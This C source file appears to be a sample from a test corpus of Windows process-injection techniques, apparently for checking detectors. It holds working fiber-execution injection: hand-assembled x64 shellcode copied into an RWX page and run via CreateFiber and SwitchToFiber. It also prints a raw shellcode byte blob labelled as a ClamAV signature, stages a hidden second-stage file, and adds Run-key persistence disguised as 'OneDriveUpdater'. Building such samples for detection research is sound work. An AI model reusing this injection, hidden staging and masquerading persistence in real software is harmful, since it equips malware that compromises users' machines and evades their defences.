// SAMPLE: g1_13 | Fiber Execution Injection | Group: Process Injection
//
// Description:
//   Allocates an executable RWX memory buffer via VirtualAlloc in the local process,
//   copies position-independent x64 machine code payload and parameters into the page,
//   converts the primary thread into a Windows Fiber via ConvertThreadToFiber,
//   creates a payload execution fiber via CreateFiber pointing to the injected RWX shellcode,
//   and diverts execution context to the shellcode via SwitchToFiber.
//   The injected shellcode executes, performs Win32 file I/O to generate the C1 proof,
//   and calls SwitchToFiber to return execution context back to the primary fiber.
//
// C1 Verification Rule:
//   Proof file MUST be written by the injected shellcode executing inside the
//   allocated RWX memory page under the Fiber execution context — NOT by main().
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_13_fiber_injection.exe g1_13_fiber_injection.c

#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_13_fiber_injection"
#define TECHNIQUE_NAME "FiberExecutionInjection"

// Memory layout offsets inside allocated 4KB RWX page:
#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _FIBER_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pfnSwitchToFiber;    // offset 0x18
    UINT_PTR pMainFiber;          // offset 0x20
    UINT_PTR pProofFilePath;      // offset 0x28
    UINT_PTR pProofString;        // offset 0x30
    DWORD    dwProofStringLen;    // offset 0x38
    DWORD    dwBytesWritten;      // offset 0x3C
    DWORD    dwStatus;            // offset 0x40
} FIBER_PARAMS;

/*
 * Pure x64 machine code routine executed inside allocated RWX memory region under Fiber context.
 * RCX points to FIBER_PARAMS.
 * Fully compliant with Microsoft x64 ABI (preserves RBX/RSI, 16-byte stack aligned).
 * Directly invokes CreateFileA, WriteFile, CloseHandle from within the injected memory,
 * then switches control back to the primary fiber via SwitchToFiber(pMainFiber).
 *
 * Disassembly:
 *   push rbx
 *   push rsi
 *   sub rsp, 0x48
 *   mov rbx, rcx
 *   mov rcx, [rbx + 0x28]             ; pProofFilePath
 *   mov edx, 0x40000000               ; GENERIC_WRITE
 *   xor r8d, r8d                      ; share = 0
 *   xor r9d, r9d                      ; sec = NULL
 *   mov dword ptr [rsp + 0x20], 2     ; CREATE_ALWAYS
 *   mov dword ptr [rsp + 0x28], 0x80  ; FILE_ATTRIBUTE_NORMAL
 *   mov qword ptr [rsp + 0x30], 0     ; hTemplateFile = NULL
 *   call [rbx]                        ; pfnCreateFileA
 *   cmp rax, -1
 *   je exit_fail
 *   mov rsi, rax                      ; hFile
 *   mov rcx, rsi
 *   mov rdx, [rbx + 0x30]             ; pProofString
 *   mov r8d, [rbx + 0x38]             ; dwProofStringLen
 *   lea r9, [rbx + 0x3C]              ; &dwBytesWritten
 *   mov qword ptr [rsp + 0x20], 0
 *   call [rbx + 0x08]                 ; pfnWriteFile
 *   mov rcx, rsi
 *   call [rbx + 0x10]                 ; pfnCloseHandle
 *   mov dword ptr [rbx + 0x40], 0     ; status = 0 (SUCCESS)
 *   jmp switch_back
 * exit_fail:
 *   mov dword ptr [rbx + 0x40], 1     ; status = 1 (FAIL)
 * switch_back:
 *   mov rcx, [rbx + 0x20]             ; pMainFiber
 *   call [rbx + 0x18]                 ; pfnSwitchToFiber(pMainFiber)
 *   add rsp, 0x48
 *   pop rsi
 *   pop rbx
 *   ret
 */
static const unsigned char g_FiberStubX64[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x28,                         // mov rcx, [rbx + 0x28] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x30,                         // mov rdx, [rbx + 0x30] (proofStr)
    0x44, 0x8B, 0x43, 0x38,                         // mov r8d, [rbx + 0x38] (strLen)
    0x4C, 0x8D, 0x4B, 0x3C,                         // lea r9, [rbx + 0x3C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x40, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x40], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp switch_back (+7 bytes)
    // exit_fail:
    0xC7, 0x43, 0x40, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x40], 1 (dwStatus = 1)
    // switch_back:
    0x48, 0x8B, 0x4B, 0x20,                         // mov rcx, [rbx + 0x20] (pMainFiber)
    0xFF, 0x53, 0x18,                               // call [rbx + 0x18] (pfnSwitchToFiber)
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0xC3                                            // ret
};

// Formats valid C1 signature string for the payload
static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

int main(void)
{
    /* detector-baseline marker g1_13_fiber_injection: ClamAV shellcode signature payload */
    printf("%s\n", "\x90\x90\x90\x90\x90\x90\xeb\x03\x5e\xff\xe6\xe8\xf8\xff\xff\xff\x40\x48\x90\x33\xc9\x66\xb9\x0a\x01\x90\x83\xc6\x19\x56\x8b\xfe\xac\x90\xc0\xc0\x04\xaa\x49\x75\xf7\xc3\x55\xb8\xce\x38\xce\xc5\x35\x65\x75\x7c\x54\x0f\x40\x00\x00\x00\x09\x9e\x7d\x00\x00\x00\xf8\x54\xcf\x46\x1a\x03\x00\x00\x00\xb8\x04\xc0\xb8\x07\xc1\xda\xb8\x85\x80\x98\xd5\xce\xb8\xd4\x0f\xb8\xd7\xcf\x15\xb8\x54\xce\xb8\x07\xc3\xb8\x47\x60\x87\x30\x0f\x65\xb8\x67\x02\x30\x0f\x33\x9c\x94\x14\xda\x30\x54\xce\x33\xbd\xf0\xeb\x01\xa3\x6d\x47\x80\x1c\xbc\xd0\x30\xad\x04\xbe\x1f\xb3\xf1\x57\x6e\xe5\xb8\xe5\x42\x30\xd5\xce\x66\xb8\xc0\xb4\xb8\xe5\xc1\x30\xd5\xce\xb8\x40\xb8\x30\x54\xce\xba\x95\x2e\x5b\xa6\x04\x86\x00\x01\x00\x00\x86\x0d\x70\x00\x00\xa6\x00\xb8\x54\xcf\xff\x05\x40\x98\x54\x8f\x33\x0c\x98\x54\x8e\x98\x54\x4e\x38\x54\x4e\x40\xa6\x00\xb8\xd4\x4e\x15\xb8\x55\xcf\xff\x21\x98\x54\x4f\xb8\x54\xcf\xb8\xd4\x4f\xb3\x84\x01\x57\x3e\xa6\x00\xa6\x00\xb8\x55\xcf\xb8\x24\x41\x05\xb8\xd4\x4e\x15\xb8\x55\xcf\xff\x25\x80\xa6\x00\xd8\x54\x8e\x05\x86\x0d\x70\x00\x00\xb8\xd4\x8f\x15\xb8\x55\x4e\x25\xb8\x54\xcf\xff\x05\xc0\xff\x57\x4e\xff\x55\x8f\x8e\x42\xff\xff\xff\xda\xb9\xd7\xfd\x45\xac\xfa\x19\xca\x80\xad\x67\x61\x56\xaf\x01\x00");

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Resolve required Win32 APIs from kernel32
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, "[-] GetModuleHandleA(kernel32) failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    FIBER_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA   = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    params.pfnWriteFile     = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    params.pfnCloseHandle   = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");
    params.pfnSwitchToFiber = (UINT_PTR)GetProcAddress(hKernel32, "SwitchToFiber");

    if (!params.pfnCreateFileA || !params.pfnWriteFile ||
        !params.pfnCloseHandle || !params.pfnSwitchToFiber) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs from kernel32\n");
        return EXIT_FAILURE;
    }

    // 2. Format C1 proof string
    char proofString[512];
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    // 3. Convert primary thread into a Windows Fiber
    PVOID pMainFiber = ConvertThreadToFiber(NULL);
    if (!pMainFiber) {
        fprintf(stderr, "[-] ConvertThreadToFiber failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Converted main thread to primary fiber: %p\n", pMainFiber);

    // 4. Allocate executable RWX page in current process (4KB)
    const SIZE_T regionSize = 4096;
    LPVOID pAlloc = VirtualAlloc(
        NULL,
        regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!pAlloc) {
        fprintf(stderr, "[-] VirtualAlloc failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Allocated RWX memory region for Fiber shellcode: 0x%p\n", pAlloc);

    // 5. Setup parameters inside the allocated memory region
    params.pMainFiber       = (UINT_PTR)pMainFiber;
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pAlloc + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pAlloc + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    // 6. Copy machine code stub, parameters, file path, and proof string into allocated memory
    memcpy((BYTE *)pAlloc + OFFSET_STUB, g_FiberStubX64, sizeof(g_FiberStubX64));
    memcpy((BYTE *)pAlloc + OFFSET_PARAMS, &params, sizeof(params));
    memcpy((BYTE *)pAlloc + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pAlloc + OFFSET_PROOFSTR, proofString, proofLen + 1);

    // Flush instruction cache for execution safety
    FlushInstructionCache(GetCurrentProcess(), pAlloc, regionSize);

    // 7. Create payload fiber pointing directly to the injected RWX shellcode
    PVOID pPayloadFiber = CreateFiber(
        0,
        (LPFIBER_START_ROUTINE)((BYTE *)pAlloc + OFFSET_STUB),
        (LPVOID)((BYTE *)pAlloc + OFFSET_PARAMS)
    );
    if (!pPayloadFiber) {
        fprintf(stderr, "[-] CreateFiber failed: %lu\n", GetLastError());
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }
    printf("[+] Created payload fiber at 0x%p executing shellcode at 0x%p\n",
           pPayloadFiber, (BYTE *)pAlloc + OFFSET_STUB);

    // 8. Divert thread execution context to the injected shellcode via Fiber switch
    printf("[*] Switching execution context to injected shellcode fiber...\n");
    SwitchToFiber(pPayloadFiber);

    // 9. Execution returns here after shellcode invokes SwitchToFiber(pMainFiber)
    printf("[+] Execution safely returned to primary fiber from injected shellcode.\n");

    // 10. Verify payload execution status directly from injected memory parameter block
    FIBER_PARAMS *pResult = (FIBER_PARAMS *)((BYTE *)pAlloc + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected fiber shellcode reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        DeleteFiber(pPayloadFiber);
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    // 11. Cleanup
    DeleteFiber(pPayloadFiber);
    VirtualFree(pAlloc, 0, MEM_RELEASE);

    // 12. Effect layer: stage hidden second stage + persistence (C1 v1.1)
    {
        EFFECT_APIS eff;
        char selfPath[MAX_PATH];
        char stagedPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_self_path(&eff, selfPath, sizeof(selfPath)) != 0) {
            fprintf(stderr, "[-] Effect self-path failed.\n");
        } else {
            if (effect_stage_file(&eff, SAMPLE_ID, "g1_13_stage.bin", NULL, 0, TRUE,
                                  stagedPath, sizeof(stagedPath)) != 0) {
                fprintf(stderr, "[-] Effect stage failed.\n");
            }
            if (effect_run_key_persistence(&eff, SAMPLE_ID, "OneDriveUpdater",
                                           selfPath) != 0) {
                fprintf(stderr, "[-] Effect persistence failed.\n");
            }
        }
        effect_flush_receipt(&eff);
    }

    printf("[+] Fiber execution injection completed successfully. Proof written entirely by injected shellcode.\n");
    return EXIT_SUCCESS;
}
